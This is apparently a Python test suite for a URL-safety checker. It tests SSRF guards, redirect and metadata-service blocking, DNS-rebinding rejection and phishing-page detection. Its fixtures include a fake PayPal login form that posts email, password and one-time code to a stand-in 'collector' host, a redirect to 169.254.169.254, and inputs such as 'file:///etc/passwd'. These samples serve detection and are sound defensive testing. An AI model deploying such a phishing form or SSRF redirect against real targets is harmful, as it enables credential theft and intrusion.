"""Tests for the safe fetcher. A local fixture server stands in for 'the internet'.

The SSRF guard correctly refuses loopback, so these tests allow exactly one thing: the fixture
port on 127.0.0.1. Every other private range stays blocked, which is what the redirect tests prove.
"""
from unittest.mock import patch
import io
import json
import os
import threading
import unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from socketserver import ThreadingMixIn

import urlcheck
import page_reader


class RemotePageReader(unittest.TestCase):
    def test_rendered_page_flows_into_scanner_evidence(self):
        target = "https://render.example.org/"
        body = {"success": True, "data": {"html": LOGIN.decode("utf-8"),
                "metadata": {"url": target, "statusCode": 200}}}
        with patch.dict(os.environ, {"FIRECRAWL_API_KEY": "fixture"}), \
             patch.object(page_reader, "build_opener") as opener, \
             patch.object(urlcheck, "_hop", side_effect=AssertionError("Expected remote reader first")), \
             patch.object(urlcheck, "resolve_public", return_value=["93.184.216.34"]) as validate, \
             patch.object(urlcheck, "domain_age_days", return_value=None), \
             patch.object(urlcheck, "reputation_lookup", return_value={}):
            opener.return_value.open.return_value = io.BytesIO(json.dumps(body).encode("utf-8"))
            result = urlcheck.inspect(target, fetch=True)
            request = opener.return_value.open.call_args[0][0]
        self.assertEqual(validate.call_count, 2)
        self.assertEqual(json.loads(request.data)["formats"], ["html"])
        self.assertNotIn("actions", json.loads(request.data))
        self.assertEqual(result["page_reader"], "firecrawl")
        self.assertTrue(result["page_content"])
        self.assertIn("password_form", result["signals"])

    def test_remote_reader_refuses_sensitive_and_private_addresses(self):
        for url in ("https://10.0.0.1/", "https://router.local/",
                    "https://person@example.org/", "https://example.org/?token=secret",
                    "https://example.org/password/reset", "https://example.org:8443/"):
            self.assertFalse(page_reader.eligible(url))

LOGIN = b"""<html><head><title>PayPal - Log in</title></head><body>
<h1>Sign in to your account</h1>
<form method="post" action="http://collector.example.invalid/steal">
<input type="text" name="email"><input type="password" name="pw"><input name="otp_code"></form></body></html>"""
BENIGN = b"<html><head><title>Robotics club</title></head><body><p>Meeting Monday at noon.</p><a href='/x'>x</a></body></html>"


class Fixture(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        p = self.path
        if p == "/login":
            return self.send(200, LOGIN)
        if p == "/ok":
            return self.send(200, BENIGN)
        if p == "/hop":
            return self.send(302, b"", {"Location": "/login"})
        if p == "/metadata":
            return self.send(302, b"", {"Location": "http://169.254.169.254/latest/meta-data/"})
        if p == "/loop":
            return self.send(302, b"", {"Location": "/loop"})
        if p == "/big":
            return self.send(200, b"<html><title>big</title>" + b"A" * 3_000_000)
        if p == "/image":
            return self.send(200, b"\x89PNG" + b"0" * 5000, {"Content-Type": "image/png"})
        self.send(404, b"nope")

    def send(self, code, body, headers=None):
        self.send_response(code)
        self.send_header("Content-Type", (headers or {}).pop("Content-Type", "text/html; charset=utf-8"))
        for k, v in (headers or {}).items():
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class ThreadingHTTPServer(ThreadingMixIn, HTTPServer):
    daemon_threads = True


class SafeFetch(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), Fixture)
        cls.port = cls.srv.server_port
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.real_is_public, cls.real_ports = staticmethod(urlcheck.is_public), urlcheck.ALLOWED_PORTS
        real = urlcheck.is_public
        urlcheck.is_public = lambda ip: ip == "127.0.0.1" or real(ip)
        urlcheck.ALLOWED_PORTS = {80, 443, cls.port}
        cls.real_getaddrinfo = urlcheck.socket.getaddrinfo
        def fixture_dns(host, port, *args, **kwargs):
            if host == "localhost":
                return [(urlcheck.socket.AF_INET, urlcheck.socket.SOCK_STREAM,
                         urlcheck.socket.IPPROTO_TCP, "", ("127.0.0.1", port))]
            return cls.real_getaddrinfo(host, port, *args, **kwargs)
        urlcheck.socket.getaddrinfo = fixture_dns

    @classmethod
    def tearDownClass(cls):
        urlcheck.is_public, urlcheck.ALLOWED_PORTS = cls.real_is_public, cls.real_ports
        urlcheck.socket.getaddrinfo = cls.real_getaddrinfo
        cls.srv.shutdown()

    def url(self, path):
        return "http://localhost:%d%s" % (self.port, path)

    def setUp(self):
        urlcheck._cache.clear()
        # Exercise only the loopback page fetch, even on a configured booth machine.
        for name, result in (("domain_age_days", None), ("reputation_lookup", {})):
            mock = patch.object(urlcheck, name, return_value=result)
            mock.start()
            self.addCleanup(mock.stop)

    def inspect_live(self, url):
        return urlcheck.inspect(url, fetch=True)

    # ---- the guard itself (uses the REAL is_public)
    def test_public_ip_rules(self):
        for bad in ("127.0.0.1", "10.1.2.3", "192.168.0.5", "172.16.0.1", "169.254.169.254", "100.64.0.1",
                    "0.0.0.0", "::1", "fe80::1", "fc00::1", "::ffff:127.0.0.1", "64:ff9b::7f00:1", "224.0.0.1"):
            self.assertFalse(self.real_is_public(bad), bad)
        for good in ("8.8.8.8", "1.1.1.1", "2606:4700:4700::1111"):
            self.assertTrue(self.real_is_public(good), good)

    def test_numeric_and_credential_hosts_are_never_fetched(self):
        for u in ("http://127.0.0.1:%d/ok" % self.port, "http://169.254.169.254/", "http://[::1]/", "http://a@localhost/"):
            ev = self.inspect_live(u)
            self.assertFalse(ev["fetched"], u)
            self.assertEqual(ev["chain"], [], u)

    def test_redirect_into_metadata_service_is_blocked(self):
        ev = self.inspect_live(self.url("/metadata"))
        self.assertFalse(ev["fetched"])
        self.assertEqual(ev["fetch_error"], "private_target")
        self.assertEqual([h["url"] for h in ev["chain"]], [self.url("/metadata")])  # never requested hop 2
        self.assertIn("private_target", ev["signals"])

    def test_dns_rebinding_style_mixed_answers_blocked(self):
        orig = urlcheck.socket.getaddrinfo
        urlcheck.socket.getaddrinfo = lambda *a, **k: [(2, 1, 6, "", ("8.8.8.8", 80)), (2, 1, 6, "", ("10.0.0.1", 80))]
        try:
            with self.assertRaises(urlcheck.Blocked):
                urlcheck.resolve_public("evil.example", 80)
        finally:
            urlcheck.socket.getaddrinfo = orig

    def test_nonstandard_port_not_fetched(self):
        ev = self.inspect_live("http://localhost:6379/")
        self.assertFalse(ev["fetched"])
        self.assertIn("nonstandard_port", ev["signals"])

    def test_redirect_loop_stops(self):
        ev = self.inspect_live(self.url("/loop"))
        self.assertEqual(ev["fetch_error"], "too_many_redirects")
        self.assertLessEqual(len(ev["chain"]), urlcheck.MAX_HOPS + 1)

    def test_body_is_capped_and_non_html_ignored(self):
        self.assertTrue(self.inspect_live(self.url("/big"))["fetched"])
        ev = self.inspect_live(self.url("/image"))
        self.assertTrue(ev["fetched"])
        self.assertEqual(ev["title"], "")

    # ---- what the page analysis finds
    def test_fake_login_page_is_found_through_a_redirect(self):
        ev = self.inspect_live(self.url("/hop"))
        self.assertEqual([h["status"] for h in ev["chain"]], [302, 200])
        self.assertEqual(ev["final_url"], self.url("/login"))
        self.assertTrue(ev["has_password_field"])
        self.assertIn("otp", ev["asks_for"])
        self.assertEqual(ev["brand_mismatch"], ["paypal"])
        for code in ("password_form", "sensitive_form", "form_posts_offsite", "brand_content_mismatch"):
            self.assertIn(code, ev["signals"])
        self.assertEqual(ev["level"], "high")

    def test_benign_page_has_no_findings(self):
        ev = self.inspect_live(self.url("/ok"))
        self.assertTrue(ev["fetched"])
        self.assertEqual(ev["title"], "Robotics club")
        self.assertEqual(ev["level"], "low")
        self.assertEqual([c for c in ev["signals"] if c != "http"], [])

    def test_malformed_input_rejected(self):
        for u in ("file:///etc/passwd", "ftp://x.com", "http://", "https://a b", "javascript:alert(1)", "http://-bad-.com", "http://a..b/"):
            with self.assertRaises(ValueError, msg=u):
                urlcheck.inspect(u)


class HostSignals(unittest.TestCase):
    def test_lookalikes(self):
        self.assertIn("paypal", urlcheck.brand_in_host("paypa1.com"))
        self.assertIn("paypal", urlcheck.brand_in_host("paypal-secure-login.xyz"))
        self.assertIn("naver", urlcheck.brand_in_host("nnaver.com") + urlcheck.brand_in_host("naver-login.top"))
        self.assertEqual(urlcheck.brand_in_host("www.paypal.com"), [])
        self.assertEqual(urlcheck.brand_in_host("accounts.google.com"), [])
        self.assertEqual(urlcheck.brand_in_host("tu.ac.kr"), [])

    def test_registrable(self):
        self.assertEqual(urlcheck.registrable("a.b.example.co.kr"), "example.co.kr")
        self.assertEqual(urlcheck.registrable("login.example.com"), "example.com")

    def test_shortener_and_tld(self):
        parts = urlcheck.urlsplit("https://bit.ly/abc")
        self.assertIn("shortener", urlcheck.host_signals(parts, "bit.ly"))
        parts = urlcheck.urlsplit("https://delivery-update.top/x")
        self.assertIn("risky_tld", urlcheck.host_signals(parts, "delivery-update.top"))


if __name__ == "__main__":
    unittest.main()
